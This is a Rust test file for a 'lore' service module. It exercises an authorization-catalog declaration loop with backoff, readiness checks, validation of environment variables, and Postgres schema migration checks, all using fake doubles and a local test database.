//! The kind loop runs against fake authz traits and a test sleep that never waits on a clock;
//! the schema and the registry run against the local Postgres, the registry with an in-memory
//! authz double.

use super::*;
use authzapi::{
    Actions, Holder, HoldersPage, Principal, PrincipalKind, ResourceAccess, ResourceServer, Resources, RoleDecl,
    RoleInfo, AUDIENCE_TAKEN, KIND_OWNED_ELSEWHERE, RESOURCE_DROPPED,
};
use catalog::{
    ACTIONS, AUDIENCE_VAR, FIRST_BACKOFF, KIND, MAX_BACKOFF, OWNER, READY_CHECK, RESOURCE_TEMPLATE_VAR,
    ROOT_DOMAINS_VAR, SERVER_READY_CHECK,
};
use opsapi::{Error, Status};
use accountsapi::{PlayerSummary, VerifiedSubject};
use service::{
    check_name, from_hex, to_hex, Listed, CREATE_REPO, MALFORMED_CURSOR, MALFORMED_ID, MALFORMED_NAME,
    MAX_PAGE_LIMIT, MAY_NOT_REGISTER, MAY_NOT_RENAME, MAY_NOT_UNREGISTER, OWNER_ACTION, REGISTERED_ELSEWHERE,
    REGISTER_RACED, REGISTRATION_PENDING, UNKNOWN_REPOSITORY, ZERO_LIMIT,
};
use sqlx::PgPool;
use std::collections::{HashMap, VecDeque};
use std::ffi::OsString;
use std::sync::atomic::{AtomicBool, Ordering};
use std::future::Future;
use std::pin::Pin;
use std::time::Duration;
use store::{RepositoryId, CREATE_INTENT, DELETE_INTENT};
use testdb::test_pool;
use tokio::sync::Notify;

/// One recorded `declare_kind` call: owner, kind, actions, and the lore readiness verdict then.
type DeclareCall = (String, String, Vec<String>, Result<(), String>);

/// One recorded `declare_resource_server` call: kind, owner, server, and the verdicts of the
/// kind's and the server's readiness checks then.
type ServerCall = (String, String, ResourceServer, Result<(), String>, Result<(), String>);

/// An `AuthzCatalog` answering `declare_kind` from `answers` and `declare_resource_server` from
/// `server_answers` (empty: Ok), recording each call with the lore readiness verdicts at the
/// time of the call, and the order of the calls.
struct FakeCatalog {
    answers: Mutex<VecDeque<Result<(), Error>>>,
    calls: Mutex<Vec<DeclareCall>>,
    ready: OnceLock<httpmw::ReadyCheck>,
    server_answers: Mutex<VecDeque<Result<(), Error>>>,
    server_calls: Mutex<Vec<ServerCall>>,
    server_ready: OnceLock<httpmw::ReadyCheck>,
    order: Mutex<Vec<&'static str>>,
    role_answers: Mutex<VecDeque<Result<(), Error>>>,
    role_calls: Mutex<Vec<(String, String, Vec<RoleDecl>)>>,
    /// The lore readiness verdict at the time of each `declare_roles` call.
    role_ready: Mutex<Vec<Result<(), String>>>,
}

impl FakeCatalog {
    /// A fake whose `declare_roles` answers from `role_answers` (empty: Ok).
    fn with_role_answers(role_answers: impl IntoIterator<Item = Result<(), Error>>) -> Arc<FakeCatalog> {
        let fake = FakeCatalog::with_server([], []);
        *fake.role_answers.lock().unwrap() = role_answers.into_iter().collect();
        fake
    }

    fn new(answers: impl IntoIterator<Item = Result<(), Error>>) -> Arc<FakeCatalog> {
        FakeCatalog::with_server(answers, [])
    }

    fn with_server(
        answers: impl IntoIterator<Item = Result<(), Error>>,
        server_answers: impl IntoIterator<Item = Result<(), Error>>,
    ) -> Arc<FakeCatalog> {
        Arc::new(FakeCatalog {
            answers: Mutex::new(answers.into_iter().collect()),
            calls: Mutex::new(Vec::new()),
            ready: OnceLock::new(),
            server_answers: Mutex::new(server_answers.into_iter().collect()),
            server_calls: Mutex::new(Vec::new()),
            server_ready: OnceLock::new(),
            order: Mutex::new(Vec::new()),
            role_answers: Mutex::new(VecDeque::new()),
            role_calls: Mutex::new(Vec::new()),
            role_ready: Mutex::new(Vec::new()),
        })
    }
}

async fn verdict(check: Option<&httpmw::ReadyCheck>) -> Result<(), String> {
    match check {
        Some(check) => check.run().await,
        None => Err("no check".into()),
    }
}

#[async_trait]
impl AuthzCatalog for FakeCatalog {
    async fn declare_kind(&self, kind: String, owner: String, actions: Vec<String>) -> Result<(), Error> {
        let verdict = match self.ready.get() {
            Some(check) => check.run().await,
            None => Ok(()),
        };
        self.calls.lock().unwrap().push((kind, owner, actions, verdict));
        self.order.lock().unwrap().push("kind");
        self.answers.lock().unwrap().pop_front().unwrap_or(Ok(()))
    }

    async fn declare_resource_server(&self, kind: String, owner: String, server: ResourceServer) -> Result<(), Error> {
        let kind_ready = verdict(self.ready.get()).await;
        let server_ready = verdict(self.server_ready.get()).await;
        self.server_calls.lock().unwrap().push((kind, owner, server, kind_ready, server_ready));
        self.order.lock().unwrap().push("server");
        self.server_answers.lock().unwrap().pop_front().unwrap_or(Ok(()))
    }
    async fn declare_roles(&self, kind: String, owner: String, roles: Vec<RoleDecl>) -> Result<(), Error> {
        let verdict = verdict(self.ready.get()).await;
        self.role_ready.lock().unwrap().push(verdict);
        self.role_calls.lock().unwrap().push((kind, owner, roles));
        self.order.lock().unwrap().push("roles");
        self.role_answers.lock().unwrap().pop_front().unwrap_or(Ok(()))
    }
}

/// Answers `declare_kind` with Conflict every time.
struct OwnedElsewhere;

#[async_trait]
impl AuthzCatalog for OwnedElsewhere {
    async fn declare_kind(&self, _kind: String, _owner: String, _actions: Vec<String>) -> Result<(), Error> {
        Err(Error::conflict(KIND_OWNED_ELSEWHERE))
    }

    async fn declare_resource_server(&self, _: String, _: String, _: ResourceServer) -> Result<(), Error> {
        unreachable!("lore with no LORE_* variables declares no resource server")
    }
    async fn declare_roles(&self, _: String, _: String, _: Vec<RoleDecl>) -> Result<(), Error> {
        unreachable!("declare_kind never lands, so no roles are declared")
    }
}

/// Never answers `declare_kind`.
struct Silent;

#[async_trait]
impl AuthzCatalog for Silent {
    async fn declare_kind(&self, _kind: String, _owner: String, _actions: Vec<String>) -> Result<(), Error> {
        std::future::pending().await
    }

    async fn declare_resource_server(&self, _: String, _: String, _: ResourceServer) -> Result<(), Error> {
        unreachable!("lore with no LORE_* variables declares no resource server")
    }
    async fn declare_roles(&self, _: String, _: String, _: Vec<RoleDecl>) -> Result<(), Error> {
        unreachable!("declare_kind never answers, so no roles are declared")
    }
}

/// The write and query handles and the accounts capabilities `init` resolves; the kind loop
/// calls none of them.
struct Unused;

#[async_trait]
impl TokenVerifier for Unused {
    async fn verify_access_token(&self, _: String, _: Vec<String>) -> Result<Option<VerifiedSubject>, Error> {
        unreachable!("the kind loop verifies no token")
    }
}

#[async_trait]
impl Directory for Unused {
    async fn players_by_id(&self, _: Vec<String>) -> Result<Vec<PlayerSummary>, Error> {
        unreachable!("the kind loop resolves no player")
    }

    async fn find_by_handle(&self, _: String) -> Result<Option<PlayerSummary>, Error> {
        unreachable!("the kind loop resolves no player")
    }
}

#[async_trait]
impl ClientDirectory for Unused {
    async fn find_client(&self, _: String) -> Result<Option<accountsapi::ClientSummary>, Error> {
        unreachable!("the kind loop resolves no client")
    }
}

#[async_trait]
impl AuthzWrite for Unused {
    async fn grant(&self, _: String, _: String, _: Principal, _: String) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }

    async fn revoke(&self, _: String, _: String, _: Principal) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }

    async fn grant_checked(
        &self,
        _: String,
        _: String,
        _: Principal,
        _: Option<String>,
        _: String,
        _: Option<String>,
    ) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }

    async fn revoke_checked(&self, _: String, _: String, _: Principal, _: String, _: Option<String>) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }

    async fn grant_global_checked(&self, _: String, _: Principal, _: Option<String>, _: String) -> Result<(), Error> {
        unreachable!("these fakes write no global role")
    }

    async fn revoke_global_checked(&self, _: String, _: Principal, _: String) -> Result<(), Error> {
        unreachable!("these fakes write no global role")
    }

    async fn grant_creator(&self, _: String, _: String, _: Principal) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }

    async fn drop_resource(&self, _: String, _: String) -> Result<(), Error> {
        unreachable!("the kind loop writes no grant")
    }
}

#[async_trait]
impl AuthzQuery for Unused {
    async fn actions(&self, _: Principal, _: String, _: Option<String>) -> Result<Actions, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn resources_for(&self, _: Principal, _: String, _: String, _: Option<String>, _: u32) -> Result<Resources, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn holders(&self, _: String, _: String, _: Option<String>, _: u32) -> Result<HoldersPage, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn roles(&self, _: String) -> Result<Vec<RoleInfo>, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn holders_of_kind(&self, _: String, _: Option<String>, _: u32) -> Result<HoldersPage, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn global_role(&self, _: Principal, _: String) -> Result<Option<String>, Error> {
        unreachable!("these fakes ask for no global role")
    }

    async fn grants_of(
        &self,
        _: Principal,
        _: String,
        _: Option<String>,
        _: u32,
    ) -> Result<authzapi::GrantsPage, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn resource_access(&self, _: Principal, _: String) -> Result<ResourceAccess, Error> {
        unreachable!("the kind loop asks nothing")
    }

    async fn audience_access(&self, _: Principal, _: String) -> Result<ResourceAccess, Error> {
        unreachable!("the kind loop asks nothing")
    }
}

/// A process environment holding only `vars`.
fn env(vars: &[(&str, &str)]) -> Env {
    let vars: HashMap<String, OsString> = vars.iter().map(|(var, value)| (var.to_string(), (*value).into())).collect();
    Box::new(move |var| vars.get(var).cloned())
}

/// Runs `register` + `init` with `catalog` under authz's catalog key and `vars` as the
/// process environment.
fn try_wired(catalog: Arc<dyn AuthzCatalog>, vars: Env) -> anyhow::Result<(Context, Lore)> {
    try_wired_with(catalog, vars, Arc::new(Unused), Arc::new(Unused))
}

/// `try_wired` with `verifier` and `directory` under accounts' keys.
fn try_wired_with(
    catalog: Arc<dyn AuthzCatalog>,
    vars: Env,
    verifier: Arc<dyn TokenVerifier>,
    directory: Arc<dyn Directory>,
) -> anyhow::Result<(Context, Lore)> {
    let ctx = Context::with_db_and_transport(lazy_pool(), asyncevents::testing::transport(lazy_pool()).handle());
    let module = init_on(&ctx, catalog, vars, verifier, directory)?;
    Ok((ctx, module))
}

/// Runs `register` + `init` on `ctx` with the authz and accounts doubles under their keys.
fn init_on(
    ctx: &Context,
    catalog: Arc<dyn AuthzCatalog>,
    vars: Env,
    verifier: Arc<dyn TokenVerifier>,
    directory: Arc<dyn Directory>,
) -> anyhow::Result<Lore> {
    let registry = ctx.registry();
    registry.provide::<dyn AuthzCatalog>(authzapi::authz_catalog_rpc::REGISTRY_KEY, catalog);
    registry.provide::<dyn AuthzWrite>(authzapi::authz_write_rpc::REGISTRY_KEY, Arc::new(Unused));
    registry.provide::<dyn AuthzQuery>(authzapi::authz_query_rpc::REGISTRY_KEY, Arc::new(Unused));
    registry.provide::<dyn TokenVerifier>(accountsapi::token_verifier_rpc::REGISTRY_KEY, verifier);
    registry.provide::<dyn Directory>(accountsapi::directory_rpc::REGISTRY_KEY, directory);
    registry.provide::<dyn ClientDirectory>(accountsapi::client_directory_rpc::REGISTRY_KEY, Arc::new(Unused));
    let module = Lore::with_env(vars);
    module.register(ctx)?;
    module.init(ctx)?;
    Ok(module)
}

/// A pool that never connects, for code that holds a pool and never uses it.
fn lazy_pool() -> PgPool {
    sqlx::postgres::PgPoolOptions::new().connect_lazy("postgres://unused@127.0.0.1:1/unused").unwrap()
}

/// The readiness checks named `name` that `init` contributed.
fn ready_checks(ctx: &Context, name: &str) -> Vec<httpmw::ReadyCheck> {
    ctx.contributions(httpmw::READINESS_SLOT).into_iter().filter(|check| check.name() == name).collect()
}

/// `try_wired` with no LORE_* variable, answering the one kind readiness check.
fn wired(catalog: Arc<dyn AuthzCatalog>) -> (Context, Lore, httpmw::ReadyCheck) {
    let (ctx, module) = try_wired(catalog, env(&[])).unwrap();
    let mut checks = ready_checks(&ctx, READY_CHECK);
    assert_eq!(checks.len(), 1, "init contributes one {READY_CHECK} check");
    (ctx, module, checks.remove(0))
}

fn lore_actions() -> Vec<String> {
    ACTIONS.iter().map(|action| action.to_string()).collect()
}

type Nap = Pin<Box<dyn Future<Output = ()>>>;

#[tokio::test]
async fn the_loop_declares_once_after_two_failures() {
    let fake = FakeCatalog::new([
        Err(Error::unavailable("authz unreachable")),
        Err(Error::unavailable("authz unreachable")),
        Ok(()),
    ]);
    let (_ctx, module, ready) = wired(fake.clone());
    let _ = fake.ready.set(ready.clone());
    assert!(ready.run().await.is_err(), "red before the first declaration");

    let mut slept = Vec::new();
    catalog::declare_until_done(&*fake, &module.catalog_state, |pause| {
        slept.push(pause);
        std::future::ready(())
    })
    .await;

    let calls = fake.calls.lock().unwrap().clone();
    assert_eq!(calls.len(), 3, "two failures, then the declaration that lands");
    for (kind, owner, actions, verdict) in &calls {
        assert_eq!((kind.as_str(), owner.as_str()), (KIND, OWNER));
        assert_eq!(actions, &lore_actions());
        assert!(verdict.is_err(), "red while no declaration has landed: {verdict:?}");
    }
    let unreachable = calls[2].3.as_ref().unwrap_err();
    assert!(unreachable.contains("authz unreachable"), "the readiness reason names the failure: {unreachable}");
    assert_eq!(slept, vec![FIRST_BACKOFF, FIRST_BACKOFF * 2]);
    assert_eq!(ready.run().await, Ok(()), "green once the kind is declared");
}

#[tokio::test]
async fn a_conflict_keeps_readiness_red_and_the_backoff_caps() {
    let (_ctx, module, ready) = wired(Arc::new(OwnedElsewhere));
    let (enough, mut stop) = tokio::sync::oneshot::channel::<()>();
    let mut enough = Some(enough);
    let mut slept = Vec::new();
    let declaring = catalog::declare_until_done(&OwnedElsewhere, &module.catalog_state, |pause| -> Nap {
        slept.push(pause);
        if slept.len() < 8 {
            return Box::pin(std::future::ready(()));
        }
        if let Some(enough) = enough.take() {
            let _ = enough.send(());
        }
        Box::pin(std::future::pending())
    });
    tokio::select! {
        _ = declaring => panic!("the loop gave up on a Conflict"),
        _ = &mut stop => {}
    }

    let secs = |s| Duration::from_secs(s);
    assert_eq!(slept, vec![secs(1), secs(2), secs(4), secs(8), secs(16), MAX_BACKOFF, MAX_BACKOFF, MAX_BACKOFF]);
    let reason = ready.run().await.unwrap_err();
    assert!(reason.contains(KIND_OWNED_ELSEWHERE), "the readiness reason names the conflict: {reason}");
}

#[tokio::test]
async fn start_declares_in_the_background_and_stop_aborts_the_loop() {
    let fake = FakeCatalog::new([]);
    let (ctx, module, ready) = wired(fake.clone());
    module.start(&ctx).await.unwrap();
    for _ in 0..1000 {
        if ready.run().await.is_ok() {
            break;
        }
        tokio::task::yield_now().await;
    }
    assert_eq!(ready.run().await, Ok(()), "the spawned loop declared the kind");
    assert_eq!(fake.calls.lock().unwrap().len(), 1);
    module.stop(&ctx).await.unwrap();

    let (ctx, module, ready) = wired(Arc::new(Silent));
    module.start(&ctx).await.unwrap();
    module.stop(&ctx).await.unwrap();
    assert!(ready.run().await.is_err(), "an unanswered declaration leaves the check red");
    assert!(module.declaring.lock().unwrap().is_none(), "stop took the loop");
}

#[tokio::test]
async fn the_roles_are_declared_after_the_kind_and_a_failure_retries() {
    let fake = FakeCatalog::with_role_answers([Err(Error::unavailable("authz unreachable")), Ok(())]);
    let (_ctx, module, ready) = wired(fake.clone());
    let mut slept = Vec::new();
    catalog::declare_until_done(&*fake, &module.catalog_state, |pause| {
        slept.push(pause);
        std::future::ready(())
    })
    .await;

    assert_eq!(*fake.order.lock().unwrap(), vec!["kind", "roles", "kind", "roles"]);
    assert_eq!(slept, vec![FIRST_BACKOFF], "the failed roles declaration was retried once");
    let calls = fake.role_calls.lock().unwrap().clone();
    let names: Vec<&str> = calls[1].2.iter().map(|role| role.name.as_str()).collect();
    assert_eq!(names, ["viewer", "developer", "lead", "admin", "repo-creator", "public-viewer"]);
    assert_eq!((calls[1].0.as_str(), calls[1].1.as_str()), (KIND, OWNER));
    let actions = |name: &str| calls[1].2.iter().find(|role| role.name == name).unwrap().actions.clone();
    assert_eq!(actions("viewer"), ["read", "presign"]);
    assert_eq!(actions("repo-creator"), ["create-repo"]);
    assert_eq!(actions("public-viewer"), ["read", "presign"]);
    assert!(actions("admin").contains(&"set-protected".to_string()), "admin sets a branch's protection");
    assert!(!actions("lead").contains(&"set-protected".to_string()), "only admin sets protection");
    for role in &calls[1].2 {
        assert!(role.actions.iter().all(|a| ACTIONS.contains(&a.as_str())), "{role:?} names a catalog action");
    }
    assert_eq!(ready.run().await, Ok(()), "green once both landed");
}

#[tokio::test]
async fn readiness_stays_red_while_the_roles_are_undeclared() {
    let fake = FakeCatalog::with_role_answers([Err(Error::conflict("held"))]);
    let (_ctx, module, ready) = wired(fake.clone());
    let _ = fake.ready.set(ready);
    let mut naps = 0;
    catalog::declare_until_done(&*fake, &module.catalog_state, |_| {
        naps += 1;
        assert!(module.catalog_state.get().is_err(), "red after the kind landed but the roles did not");
        std::future::ready(())
    })
    .await;
    assert_eq!(naps, 1);
    // The roles call itself ran with the kind declared; readiness must already be red then, so
    // one loop for both (not a kind loop that turns it green, then a roles loop) is pinned.
    let during = fake.role_ready.lock().unwrap().clone();
    assert_eq!(during.len(), 2, "one failed call, one retry");
    assert_eq!(during[0], Err("lore resource kind and roles not declared yet".into()), "red while the roles call is pending, kind already accepted");
}

const AUDIENCE: &str = "https://lore.example.com";
const TEMPLATE: &str = "https://lore.example.com/repo/{id}";

fn lore_env() -> Env {
    env(&[(AUDIENCE_VAR, AUDIENCE), (RESOURCE_TEMPLATE_VAR, TEMPLATE)])
}

/// What lore declares with `lore_env`: the wildcard `urc-*` and the nine repository actions, never
/// `create-repo`.
fn lore_server() -> ResourceServer {
    ResourceServer {
        audience: AUDIENCE.into(),
        resource_template: TEMPLATE.into(),
        resource_id_template: "urc-{id}".into(),
        resource_wildcard: "urc-*".into(),
        required_action: "read".into(),
        actions: [
            "read",
            "write",
            "owner",
            "admin",
            "migrate",
            "push-protected",
            "obliterate",
            "presign",
            "set-protected",
        ]
        .map(String::from)
        .to_vec(),
        root_domains: Vec::new(),
    }
}

#[tokio::test]
async fn one_lore_variable_alone_fails_init() {
    for (vars, expect) in [
        ((AUDIENCE_VAR, AUDIENCE), "LORE_AUDIENCE is set but LORE_RESOURCE_TEMPLATE is not"),
        ((RESOURCE_TEMPLATE_VAR, TEMPLATE), "LORE_RESOURCE_TEMPLATE is set but LORE_AUDIENCE is not"),
    ] {
        let err = try_wired(FakeCatalog::new([]), env(&[vars])).err().expect(expect);
        assert!(err.to_string().contains(expect), "{expect}: {err:#}");
    }
}

#[tokio::test]
async fn a_pair_validate_refuses_fails_init() {
    for (audience, template, field) in [
        // A URL with a host that is not a web audience: authzapi::is_web_audience, inside validate.
        ("https:lore.example.com", TEMPLATE, "server.audience:"),
        ("https:/lore.example.com", TEMPLATE, "server.audience:"),
        ("lore", TEMPLATE, "server.audience:"),
        ("", TEMPLATE, "server.audience:"),
        (AUDIENCE, "https://lore.example.com/repo", "server.resource_template:"),
        (AUDIENCE, "https://lore.example.com/repo/{id}#top", "server.resource_template:"),
        (AUDIENCE, "", "server.resource_template:"),
    ] {
        let vars = env(&[(AUDIENCE_VAR, audience), (RESOURCE_TEMPLATE_VAR, template)]);
        let err = try_wired(FakeCatalog::new([]), vars).err().expect(audience);
        let err = err.to_string();
        assert!(err.starts_with("invalid LORE_AUDIENCE or LORE_RESOURCE_TEMPLATE: "), "{audience} {template}: {err}");
        assert!(err.contains(field), "{audience} {template}: {err}");
    }
}

#[tokio::test]
async fn a_lore_variable_that_is_not_utf8_fails_init() {
    #[cfg(windows)]
    let raw: OsString = std::os::windows::ffi::OsStringExt::from_wide(&[0xD800]);
    #[cfg(unix)]
    let raw: OsString = std::os::unix::ffi::OsStringExt::from_vec(vec![0xff]);
    for var in [AUDIENCE_VAR, RESOURCE_TEMPLATE_VAR, ROOT_DOMAINS_VAR, LOGIN_AUDIENCE_VAR] {
        let raw = raw.clone();
        let vars: Env = Box::new(move |asked| if asked == var { Some(raw.clone()) } else { None });
        let err = try_wired(FakeCatalog::new([]), vars).err().expect(var);
        assert_eq!(err.to_string(), format!("invalid {var}: value is not valid UTF-8"));
    }
}

#[tokio::test]
async fn root_domains_without_the_pair_fail_init() {
    let expect = "LORE_ROOT_DOMAINS is set but LORE_AUDIENCE and LORE_RESOURCE_TEMPLATE are not";
    let err = try_wired(FakeCatalog::new([]), env(&[(ROOT_DOMAINS_VAR, "lore.example.com")])).err().expect(expect);
    assert!(err.to_string().contains(expect), "{err:#}");
    for (var, value) in [(AUDIENCE_VAR, AUDIENCE), (RESOURCE_TEMPLATE_VAR, TEMPLATE)] {
        let vars = env(&[(var, value), (ROOT_DOMAINS_VAR, "lore.example.com")]);
        let err = try_wired(FakeCatalog::new([]), vars).err().expect(var);
        assert!(err.to_string().starts_with(&format!("{var} is set but ")), "{var}: {err:#}");
    }
}

#[tokio::test]
async fn root_domains_validate_refuses_fail_init() {
    for domains in [
        "",
        ",",
        "lore.example.com,",
        ",lore.example.com",
        "lore.example.com,,example.net",
        "lore.example.com, example.net",
        " lore.example.com",
        "Lore.example.com",
        "lore.example.com.",
        "lore.example.com,lore.example.com",
        "a.example,b.example,c.example,d.example,e.example",
    ] {
        let vars = env(&[(AUDIENCE_VAR, AUDIENCE), (RESOURCE_TEMPLATE_VAR, TEMPLATE), (ROOT_DOMAINS_VAR, domains)]);
        let err = try_wired(FakeCatalog::new([]), vars).err().expect(domains).to_string();
        assert!(err.starts_with("invalid LORE_ROOT_DOMAINS: server.root_domains"), "{domains:?}: {err}");
    }
}

/// The comma-separated domains are the server's root domains as written, in order; unset, none.
#[test]
fn root_domains_with_the_pair_are_the_servers() {
    let vars = env(&[
        (AUDIENCE_VAR, AUDIENCE),
        (RESOURCE_TEMPLATE_VAR, TEMPLATE),
        (ROOT_DOMAINS_VAR, "lore.example.com,localhost"),
    ]);
    let server = catalog::resource_server(&*vars).unwrap().unwrap();
    let mut want = lore_server();
    want.root_domains = vec!["lore.example.com".into(), "localhost".into()];
    assert_eq!(server, want);
    assert_eq!(catalog::resource_server(&*lore_env()).unwrap().unwrap(), lore_server(), "unset: none");
}

#[tokio::test]
async fn no_lore_variable_declares_no_resource_server_and_adds_no_check() {
    let fake = FakeCatalog::new([]);
    let (ctx, module) = try_wired(fake.clone(), env(&[])).unwrap();
    assert!(ready_checks(&ctx, SERVER_READY_CHECK).is_empty(), "no {SERVER_READY_CHECK} check");
    let ready = ready_checks(&ctx, READY_CHECK).remove(0);
    module.start(&ctx).await.unwrap();
    for _ in 0..1000 {
        if ready.run().await.is_ok() && module.declaring.lock().unwrap().as_ref().is_some_and(|task| task.is_finished()) {
            break;
        }
        tokio::task::yield_now().await;
    }
    assert!(module.declaring.lock().unwrap().as_ref().is_some_and(|task| task.is_finished()), "the task ended");
    module.stop(&ctx).await.unwrap();
    assert_eq!(*fake.order.lock().unwrap(), vec!["kind", "roles"], "the kind and its roles, no server");
}

#[tokio::test]
async fn both_lore_variables_declare_the_kind_then_the_resource_server() {
    let fake = FakeCatalog::new([]);
    let (ctx, module) = try_wired(fake.clone(), lore_env()).unwrap();
    let mut checks = ready_checks(&ctx, SERVER_READY_CHECK);
    assert_eq!(checks.len(), 1, "init contributes one {SERVER_READY_CHECK} check");
    let server_ready = checks.remove(0);
    let _ = fake.ready.set(ready_checks(&ctx, READY_CHECK).remove(0));
    let _ = fake.server_ready.set(server_ready.clone());
    assert!(server_ready.run().await.is_err(), "red before the declaration");

    module.start(&ctx).await.unwrap();
    for _ in 0..1000 {
        if server_ready.run().await.is_ok() {
            break;
        }
        tokio::task::yield_now().await;
    }
    module.stop(&ctx).await.unwrap();

    assert_eq!(server_ready.run().await, Ok(()), "green once the server is declared");
    assert_eq!(*fake.order.lock().unwrap(), vec!["kind", "roles", "server"], "the kind first");
    let calls = fake.server_calls.lock().unwrap().clone();
    assert_eq!(calls.len(), 1);
    let (kind, owner, server, kind_ready, ready_then) = &calls[0];
    assert_eq!((kind.as_str(), owner.as_str()), (KIND, OWNER));
    assert_eq!(server, &lore_server());
    assert_eq!(kind_ready, &Ok(()), "the kind had landed");
    assert!(ready_then.is_err(), "red while the declaration is in flight");
}

#[tokio::test]
async fn a_failing_server_declaration_keeps_its_check_red_and_backs_off() {
    let fake = FakeCatalog::with_server(
        [],
        [Err(Error::unavailable("authz unreachable")), Err(Error::conflict(AUDIENCE_TAKEN)), Ok(())],
    );
    let (ctx, module) = try_wired(fake.clone(), lore_env()).unwrap();
    let server_ready = ready_checks(&ctx, SERVER_READY_CHECK).remove(0);
    let _ = fake.server_ready.set(server_ready.clone());
    let server = module.server.get().cloned().flatten().expect("both variables set");

    let mut slept = Vec::new();
    catalog::declare_server_until_done(&*fake, &server, &module.server_state, |pause| {
        slept.push(pause);
        std::future::ready(())
    })
    .await;

    let calls = fake.server_calls.lock().unwrap().clone();
    assert_eq!(calls.len(), 3, "two failures, then the declaration that lands");
    for (_, _, declared, _, verdict) in &calls {
        assert_eq!(declared, &lore_server());
        assert!(verdict.is_err(), "red while no declaration has landed: {verdict:?}");
    }
    let taken = calls[2].4.as_ref().unwrap_err();
    assert!(taken.contains(AUDIENCE_TAKEN), "the readiness reason names the conflict: {taken}");
    assert_eq!(slept, vec![FIRST_BACKOFF, FIRST_BACKOFF * 2]);
    assert_eq!(server_ready.run().await, Ok(()), "green once the server is declared");
}

/// The declaration exactly as `init` builds it from an operator's variables, passed through
/// authzapi's own rules: lore's catalog, not a copy of it, must fit them.
#[test]
fn the_declaration_lore_builds_passes_validate() {
    let server = catalog::resource_server(&*lore_env()).unwrap().expect("both variables set");
    server.validate().unwrap();
    assert_eq!(server, lore_server());
}

#[tokio::test]
async fn the_schema_runs_twice_and_holds_16_byte_ids() {
    let Some(pool) = test_pool().await else { return };
    let ctx = Context::with_db(pool.clone());
    let module = Lore::with_env(login_env());
    module.migrate(&ctx).await.unwrap();
    module.migrate(&ctx).await.unwrap();

    let mut tx = pool.begin().await.unwrap();
    let id: Vec<u8> = sqlx::query_scalar("SELECT decode(md5(random()::text), 'hex')")
        .fetch_one(&mut *tx)
        .await
        .unwrap();
    assert_eq!(id.len(), 16);
    sqlx::query("INSERT INTO lore.repositories (id, name, registered_by) VALUES ($1, 'repo', 'p1')")
        .bind(&id)
        .execute(&mut *tx)
        .await
        .unwrap();
    let granted: bool = sqlx::query_scalar("SELECT granted FROM lore.repositories WHERE id = $1")
        .bind(&id)
        .fetch_one(&mut *tx)
        .await
        .unwrap();
    assert!(!granted, "a row starts ungranted");
    let short = sqlx::query("INSERT INTO lore.repositories (id, name, registered_by) VALUES ($1, 'short', 'p1')")
        .bind(&id[..15])
        .execute(&mut *tx)
        .await
        .unwrap_err();
    let code = short.as_database_error().and_then(|e| e.code()).map(|c| c.to_string());
    assert_eq!(code.as_deref(), Some("23514"), "a 15-byte id breaks the length check: {short}");
    tx.rollback().await.unwrap();
}

#[tokio::test]
async fn migrate_refuses_tables_without_their_added_columns() {
    let Some(pool) = test_pool().await else { return };
    let schema: String = sqlx::query_scalar("SELECT 'lore_stale_' || replace(gen_random_uuid()::text, '-', '')")
        .fetch_one(&pool)
        .await
        .unwrap();
    let run = |sql: String| {
        let pool = pool.clone();
        async move { sqlx::query(sqlx::AssertSqlSafe(sql)).execute(&pool).await.unwrap() }
    };
    refuse_stale_tables(&pool, &schema).await.expect("an absent table passes");
    run(format!("CREATE SCHEMA {schema}")).await;
    run(format!("CREATE TABLE {schema}.repositories (id bytea PRIMARY KEY, name text NOT NULL)")).await;
    let refused = refuse_stale_tables(&pool, &schema).await.unwrap_err().to_string();
    let remedy = format!("DROP SCHEMA {schema} CASCADE");
    assert!(refused.contains("repositories has no registered_by column") && refused.contains(&remedy), "{refused}");
    run(format!("ALTER TABLE {schema}.repositories ADD COLUMN registered_by text NOT NULL")).await;
    let refused = refuse_stale_tables(&pool, &schema).await.unwrap_err().to_string();
    assert!(refused.contains("repositories has no granted column") && refused.contains(&remedy), "{refused}");
    run(format!("ALTER TABLE {schema}.repositories ADD COLUMN granted boolean NOT NULL DEFAULT false")).await;
    let added = [
        ("repositories", "description", "text"),
        ("repositories", "default_branch", "text"),
        ("repositories", "last_push_at", "timestamptz"),
        ("repositories", "last_push_by", "text"),
        ("repositories", "generation", "bigint"),
    ];
    for (table, column, kind) in added {
        let refused = refuse_stale_tables(&pool, &schema).await.unwrap_err().to_string();
        let missing = format!("{table} has no {column} column");
        assert!(refused.contains(&missing) && refused.contains(&remedy), "{refused}");
        run(format!("ALTER TABLE {schema}.{table} ADD COLUMN {column} {kind}")).await;
    }
    refuse_stale_tables(&pool, &schema).await.expect("current repositories and absent intents and locks pass");
    let intents = "repository_intents (repository_id bytea, action text, player_id text, name text)";
    run(format!("CREATE TABLE {schema}.{intents}")).await;
    for column in ["description", "default_branch"] {
        let refused = refuse_stale_tables(&pool, &schema).await.unwrap_err().to_string();
        let missing = format!("repository_intents has no {column} column");
        assert!(refused.contains(&missing) && refused.contains(&remedy), "{refused}");
        run(format!("ALTER TABLE {schema}.repository_intents ADD COLUMN {column} text")).await;
    }
    refuse_stale_tables(&pool, &schema).await.expect("current repositories and intents and an absent locks pass");
    run(format!("CREATE TABLE {schema}.locks (repository bytea, branch bytea, hash bytea, path text, owner text)")).await;
    let refused = refuse_stale_tables(&pool, &schema).await.unwrap_err().to_string();
    assert!(refused.contains("locks has no locked_at column") && refused.contains(&remedy), "{refused}");
    run(format!("ALTER TABLE {schema}.locks ADD COLUMN locked_at timestamptz")).await;
    refuse_stale_tables(&pool, &schema).await.expect("current tables pass");
    run(format!("DROP SCHEMA {schema} CASCADE")).await;
}

// The registry.

/// One call the registry made to authz. A grant or drop records whether the repository's row
/// existed when authz was called.
#[derive(Clone, Debug, PartialEq, Eq)]
enum Call {
    Actions(String, Option<String>),
    ResourcesFor(Option<String>, u32),
    GrantCreator(String, String, bool),
    Drop(String, bool),
    Holders(String),
}

